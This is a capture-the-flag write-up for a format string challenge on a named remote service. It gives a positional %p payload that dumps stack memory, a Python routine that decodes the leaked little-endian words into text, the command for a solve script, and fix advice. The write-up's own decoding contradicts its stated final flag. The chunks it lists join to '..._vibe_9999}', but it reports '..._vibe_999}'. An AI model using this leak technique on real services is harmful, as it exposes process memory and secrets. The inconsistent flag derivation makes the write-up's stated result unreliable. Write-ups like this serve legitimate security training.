# pwn_format_string Write-up

## Challenge Information

- Challenge name: `pwn_format_string`
- Category: Pwn
- Goal: leak the flag from the running service
- Access:
  - Host: `gateway.sanchoi.iahn.hanoi.vn`
  - Port: `30037`

## Vulnerability Overview

This challenge is vulnerable to a classic format string bug.

The service prompts for a diagnostic query and then prints our input back through an unsafe formatting function. Because the input is treated as a format string, we can use specifiers such as `%p` to dump stack values.

Once enough stack values are leaked, the flag bytes can be recovered directly from memory.

## Step 1. Identifying the Format String Primitive

After connecting to the challenge, the service waits for input at:

```text
Diagnostic Query):
```

That strongly suggests our input is later passed into something like:

```c
printf(user_input);
```

instead of:

```c
printf("%s", user_input);
```

To verify the bug, the usual approach is to send payloads such as:

```text
%p %p %p %p
```

If the service responds with stack-like addresses and values, the format string vulnerability is confirmed.

## Step 2. Dumping a Useful Stack Range

The working exploit leaks stack arguments from offset 8 through 24:

```python
payload = " ".join(f"%{i}$p" for i in range(8, 25))
```

This produces output like:

```text
0x746d667b47414c46 0x61656c5f7274735f 0x5f6b636174735f6b 0x3939395f65626976 0xa7d39
```

Each leaked pointer-sized value may contain part of the flag bytes in little-endian order.

## Step 3. Reconstructing the Flag

The leaked values are hexadecimal words. To convert them back into text:

1. remove the `0x` prefix
2. decode the bytes
3. reverse them because the architecture stores them in little-endian order
4. keep only printable ASCII characters

That logic is implemented in the helper function:

```python
def hex_to_ascii(hex_val: str) -> str:
    if hex_val in {"(nil)", "0x0"}:
        return ""
    raw = hex_val.replace("0x", "")
    if len(raw) % 2:
        raw = "0" + raw
    data = bytes.fromhex(raw)[::-1]
    return "".join(chr(b) for b in data if 32 <= b <= 126)
```

By concatenating the decoded chunks from the leaked stack values, the flag becomes visible.

Using the real challenge output:

```text
0x746d667b47414c46
0x61656c5f7274735f
0x5f6b636174735f6b
0x3939395f65626976
0xa7d39
```

The decoding works out as:

```text
0x746d667b47414c46 -> FLAG{fmt
0x61656c5f7274735f -> _str_lea
0x5f6b636174735f6b -> k_stack_
0x3939395f65626976 -> vibe_999
0xa7d39            -> 9}\n
```

So the final reconstructed flag is:

```text
FLAG{fmt_str_leak_stack_vibe_999}
```

## Step 4. Exploit Script

The exploit script is available here:

- [solve.py](</d:/ctf/iahn/pwn_format_string/solve.py>)

Its workflow is:

1. connect to the remote challenge
2. send the access token
3. wait for the diagnostic prompt
4. send a positional format-string payload
5. parse the leaked stack values
6. decode the leaked words into ASCII text

Run it with:

```powershell
cd "d:\ctf\iahn\pwn_format_string"
python solve.py
```

## Step 5. Why This Works

The bug exists because user-controlled input is interpreted as a format string.

With `%p`, `%x`, `%s`, or positional forms like `%8$p`, the program reads values from the stack even though we never supplied them as normal arguments.

This gives us an unintended read primitive. In this challenge, that primitive is enough because the flag is already present in memory and can be reconstructed from leaked stack words.

## Step 6. Root Cause

The root cause is an unsafe formatting call.

An unsafe version looks like:

```c
printf(user_input);
```

Instead, the program should always use a fixed format string:

```c
printf("%s", user_input);
```

## Step 7. How to Fix It

To prevent this class of bug:

1. never pass attacker-controlled input as the format string
2. always use constant format strings such as `"%s"`
3. enable compiler warnings for format issues
4. use modern hardening flags and runtime mitigations

## Conclusion

This was a straightforward format string leak challenge.

The exploitation flow was:

1. identify unsafe format-string handling
2. leak a useful stack range with positional `%p`
3. decode little-endian hex words into printable text
4. reconstruct the flag from memory

The solve script automates the leak and decoding process directly against the remote service.

Final flag:

```text
FLAG{fmt_str_leak_stack_vibe_999}
```
